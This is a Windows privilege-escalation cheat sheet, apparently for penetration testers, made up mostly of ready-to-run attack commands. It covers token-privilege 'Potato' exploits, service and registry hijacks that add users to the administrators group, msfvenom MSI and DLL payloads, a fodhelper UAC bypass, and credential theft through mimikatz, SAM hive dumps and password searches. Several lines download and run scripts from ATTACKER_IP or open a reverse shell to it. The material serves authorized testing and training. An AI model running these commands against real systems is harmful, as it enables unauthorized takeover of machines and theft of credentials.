# Windows Privilege Escalation

Authorized testing only. Enumerate first; let findings pick the exploit.

---

## 1. Automated enumeration

```
PS> IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/winPEAS.ps1')
C:\> winPEASx64.exe
PS> .\PowerUp.ps1; Invoke-AllChecks
PS> .\Seatbelt.exe -group=all
PS> .\SharpUp.exe audit
C:\> accesschk.exe /accepteula      # sysinternals, used throughout below
```

## 2. System / user context

```
whoami /all                          # groups + PRIVILEGES (critical)
whoami /priv
systeminfo
hostname
echo %USERNAME% %USERDOMAIN%
net user; net user %USERNAME%
net localgroup; net localgroup administrators
query user; qwinsta
set                                  # environment
wmic qfe get Caption,Description,HotFixID,InstalledOn   # patch level for kernel exploits
cmd /c ver
[System.Environment]::OSVersion.Version
```

## 3. Token privileges  (fast SYSTEM if present)

`whoami /priv` — look for these **Enabled**:

- **SeImpersonatePrivilege / SeAssignPrimaryToken** → Potato family:
```
C:\> PrintSpoofer.exe -i -c cmd                 # Win10/2019 (spooler)
C:\> GodPotato -cmd "cmd /c whoami"             # broad 2012R2–2022
C:\> JuicyPotatoNG.exe -t * -p cmd.exe
C:\> SweetPotato.exe -p cmd.exe
```
- **SeBackupPrivilege / SeRestorePrivilege** → read any file / grab hives:
```
reg save HKLM\SAM sam.hiv; reg save HKLM\SYSTEM sys.hiv
robocopy /b C:\Windows\NTDS . ntds.dit          # on a DC
# then secretsdump offline (see AD / post-ex)
```
- **SeDebugPrivilege** → dump LSASS / migrate into SYSTEM process.
- **SeTakeOwnership** → take a privileged binary/file, replace it.
- **SeLoadDriver**, **SeManageVolume**, **SeTcb** — each has a documented path.

## 4. Service misconfigurations

```
# Enumerate services + their binary paths
PS> Get-CimInstance win32_service | Select Name,StartName,State,PathName
C:\> sc query; sc qc SERVICE_NAME
C:\> wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows"
```

### a) Insecure service permissions (you can reconfigure it)
```
C:\> accesschk.exe /accepteula -uwcqv "Authenticated Users" *
C:\> accesschk.exe /accepteula -uwcqv %USERNAME% *
# If you have SERVICE_CHANGE_CONFIG / WRITE_DAC:
sc config SERVICE_NAME binpath= "cmd /c net localgroup administrators USER /add"
sc config SERVICE_NAME obj= LocalSystem start= auto
net stop SERVICE_NAME && net start SERVICE_NAME
# PowerUp: Invoke-ServiceAbuse -Name SERVICE_NAME -UserName domain\user
```

### b) Unquoted service path
```
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows" | findstr /i /v """
# e.g. path = C:\Program Files\Some App\svc.exe  (unquoted, space)
# drop malicious: C:\Program.exe  or  C:\Program Files\Some.exe  (need write to that dir)
```

### c) Weak file/folder perms on the service binary (overwrite it)
```
accesschk.exe /accepteula -quvw "C:\Path\To\service.exe"
# If writable: replace exe with payload, restart service.
```

### d) Writable service registry
```
accesschk.exe /accepteula -kvuqsw "Authenticated Users" HKLM\System\CurrentControlSet\Services
reg add HKLM\SYSTEM\CurrentControlSet\Services\SVC /v ImagePath /t REG_EXPAND_SZ /d "payload" /f
```

## 5. Registry / installer escalation

```
# AlwaysInstallElevated (both must = 1) → run any MSI as SYSTEM
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/exec CMD="net localgroup administrators USER /add" -f msi -o eq.msi
msiexec /quiet /qn /i eq.msi

# Autorun binaries that are writable
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
accesschk.exe /accepteula -wvu "C:\path\autorun.exe"
```

## 6. Credential hunting

```
# Saved / stored creds
cmdkey /list
runas /savecred /user:ADMIN cmd.exe
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

# Unattended / provisioning files
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\Windows\System32\sysprep\sysprep.xml
findstr /si password *.xml *.ini *.config *.txt 2>nul
dir /s *pass* *cred* *vnc* *.config 2>nul

# WiFi
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear

# Browser / tooling creds, PuTTY sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
# Powershell history
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt

# Vault / DPAPI (SeDebug or admin helps)
PS> Get-WebCredential; vaultcmd /list
C:\> mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit   # admin
C:\> mimikatz.exe "lsadump::sam" "lsadump::secrets" exit
```

## 7. UAC bypass (medium → high integrity, admin user)

```
whoami /groups | findstr /i "Label"          # Medium vs High integrity
# fodhelper, computerdefaults, sdclt, eventvwr, etc. — use UACME or:
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /f
start fodhelper.exe
```

## 8. Scheduled tasks

```
schtasks /query /fo LIST /v | findstr /i "TaskName Run Author"
# Task runs as SYSTEM but points to a writable binary/script → replace it.
accesschk.exe /accepteula -quvw "C:\path\task_action.exe"
```

## 9. DLL hijacking / PATH

```
# Writable dir in PATH or next to a privileged exe that loads a missing DLL.
echo %PATH%
# Use Process Monitor (procmon) → filter Result=NAME NOT FOUND, Path ends .dll
# Drop a malicious DLL with a matching name in a writable, earlier-searched dir.
```

## 10. Kernel / OS exploits (match to patch level)

```
systeminfo > sysinfo.txt
# Windows Exploit Suggester NG:
attacker$ python3 wes.py sysinfo.txt
# Common: PrintNightmare CVE-2021-34527, HiveNightmare/SeriousSAM CVE-2021-36934,
#         CVE-2021-1675, CVE-2020-1472 (ZeroLogon, DC), CVE-2022-21882 (win32k).
# HiveNightmare (SAM/SYSTEM/SECURITY readable by users on some Win10 builds):
icacls C:\Windows\System32\config\SAM           # check for BUILTIN\Users:(R)
```

## 11. Stabilize / move

```
# Reverse shell listener on attacker:  nc -lvnp 443
PS> IEX(IWR http://ATTACKER_IP/shell.ps1 -UseBasicParsing)
# nishang Invoke-PowerShellTcp, or msfvenom windows/x64/shell_reverse_tcp
# RunasCs for creds-in-hand lateral:
C:\> RunasCs.exe USER PASS cmd.exe -r ATTACKER_IP:443
```

---

## 12. Privilege table & more vectors

### Every exploitable token privilege (`whoami /priv`)
| Privilege | Abuse |
|-----------|-------|
| SeImpersonatePrivilege | Potato family (PrintSpoofer/GodPotato/JuicyPotatoNG) → SYSTEM |
| SeAssignPrimaryTokenPrivilege | same as above |
| SeDebugPrivilege | dump/inject LSASS, migrate to SYSTEM process |
| SeBackupPrivilege | read any file; copy SAM/SYSTEM/NTDS |
| SeRestorePrivilege | write any file; overwrite a service binary, or UtilMan/sethc |
| SeTakeOwnershipPrivilege | take ownership of a privileged file/key, then replace |
| SeLoadDriverPrivilege | load a vulnerable signed driver (BYOVD) |
| SeManageVolumePrivilege | gain write to C:\ root → DLL plant |
| SeTcbPrivilege / SeCreateTokenPrivilege | forge a SYSTEM token |

```cmd
:: SeRestore/SeBackup "sticky keys as SYSTEM" style replace (needs the privilege):
:: take sethc.exe / Utilman.exe and swap with cmd.exe, trigger at logon screen.
:: SeBackup grab of the hives:
reg save HKLM\SAM sam & reg save HKLM\SYSTEM system & reg save HKLM\SECURITY security
```

### DLL hijacking (worked flow)
```
1. Run Procmon, filter: Result is "NAME NOT FOUND" AND Path ends with ".dll"
2. Find a privileged process loading a missing DLL from a writable/earlier dir.
3. Build a payload DLL (msfvenom -p windows/x64/exec ... -f dll) named to match.
4. Drop it, restart the process/service.  (LOLBAS has known-hijackable binaries.)
```

### More Potato / SYSTEM
```cmd
GodPotato -cmd "cmd /c whoami"       :: broad 2012R2–2022
DeadPotato / EfsPotato / SharpEfsPotato
PrintSpoofer64.exe -i -c cmd         :: spooler on Win10/2019
```

### Saved credentials & autologon
```cmd
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
dir /s /b C:\Users\*\AppData\*\*.kdbx 2>nul
:: WiFi / RDP
netsh wlan show profile name="SSID" key=clear
```

### Privileged local groups
```
Backup Operators  -> SeBackup/SeRestore -> grab SAM/SYSTEM/NTDS offline
Server Operators  -> reconfigure a service to run your payload as SYSTEM
DnsAdmins         -> load a malicious DLL via dnscmd (needs DNS server)
Hyper-V Admins / Print Operators / Event Log Readers -> known escalation paths
```

### Unquoted service path (worked)
```cmd
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows" | findstr /i /v """
:: path = C:\Program Files\Vuln App\svc.exe  -> if you can write C:\Program Files\Vuln\
:: drop Vuln.exe (or Program.exe at C:\) and restart the service.
```
